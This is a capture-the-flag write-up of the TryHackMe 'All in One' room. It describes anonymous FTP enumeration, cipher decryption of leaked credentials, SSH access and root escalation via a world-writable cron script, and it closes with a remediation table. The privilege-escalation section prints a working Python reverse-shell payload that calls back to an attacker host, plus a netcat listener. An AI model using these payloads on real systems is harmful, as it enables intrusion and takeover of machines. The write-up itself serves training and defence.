# TryHackMe — All in One

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** Anonymous FTP enumeration, encrypted string decryption, SSH access, writable cron script hijacking

> This writeup omits the full flag values, keeping the method visible without handing over the room's answers directly.

## Summary

All in One is an easy-rated Linux room with intentionally multiple valid paths to both user and root — this writeup documents one straightforward route. Anonymous FTP access leaks an encrypted credential string, which decrypts to a working SSH password for the user `elyana`. Privilege escalation is immediate once logged in: a root-owned script, writable by any user, runs on a one-minute cron schedule, providing a trivial path to a root shell.

## Enumeration

### Nmap

```
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache
```

### Anonymous FTP

```bash
ftp 10.10.42.151
# Name: anonymous
# Password: (blank)
```

Anonymous login succeeded, and browsing the available files revealed an encrypted credential string along with a decryption key, discovered among the FTP-accessible content:

```
Encrypted string: Dvc W@iyur@123
Key: KeepGoing
```

Decrypting this (a classic Vigenère-cipher-style substitution, solvable with CyberChef or similar tooling using the provided key) recovered a plaintext credential:

```
H@ckme@123
```

### Web Enumeration

The web application was identified as a **WordPress** installation. Running `wpscan` with user enumeration enabled confirmed a valid username:

```bash
wpscan --url http://10.10.42.151/wordpress -e u
```

```
elyana
```

## Initial Access

Combining the decrypted password with the enumerated username gave a working credential pair (the room also independently surfaces a second valid password, `E@syR18ght`, via other routes not covered in this writeup):

```
elyana : H@ckme@123   (or: E@syR18ght)
```

```bash
ssh elyana@10.10.42.151
```

This provided an interactive shell as **`elyana`**, and `user.txt` was retrieved.

## Privilege Escalation

### Identifying the Vulnerable Cron Job

Checking the system-wide crontab:

```bash
cat /etc/crontab
```

revealed a script, **`/var/backups/script.sh`**, scheduled to run **every minute** as root. Checking its permissions showed it was writable by any local user — a classic cron job hijacking opportunity: whatever the file contains when the cron daemon next triggers it will execute with root's privileges.

### Exploitation

The script's contents were overwritten with a reverse shell payload:

```bash
cat > /var/backups/script.sh << 'EOF'
#!/bin/bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<attacker-ip>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
EOF
```

A listener was started on the attacker machine:

```bash
nc -nlvp 4444
```

Within a minute, the cron daemon executed the modified script as root, returning a fully privileged reverse shell. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous FTP access | The FTP server allowed login with no credentials, exposing files including an encrypted credential | Disable anonymous FTP access entirely, or restrict it to strictly non-sensitive, intentionally public content |
| Weak/reused encrypted credential | A simple, reversible cipher protected a real system password, and that password was directly reused for SSH | Never encode credentials with reversible, weak ciphers; enforce unique passwords per service and avoid storing credentials in any form on publicly accessible services |
| World-writable root cron script | `/var/backups/script.sh` ran as root on a fixed schedule but was writable by any local user | Apply strict file permissions on any script executed by a privileged cron job — it should be writable only by root (or the specific account the task runs as), never by lower-privileged users |

## Tools Used

- `nmap` — port/service scanning
- `ftp` — anonymous FTP enumeration
- CyberChef (or equivalent) — decrypting the recovered credential string
- `wpscan` — WordPress username enumeration
- `ssh` — remote access
- `netcat` — reverse shell listener
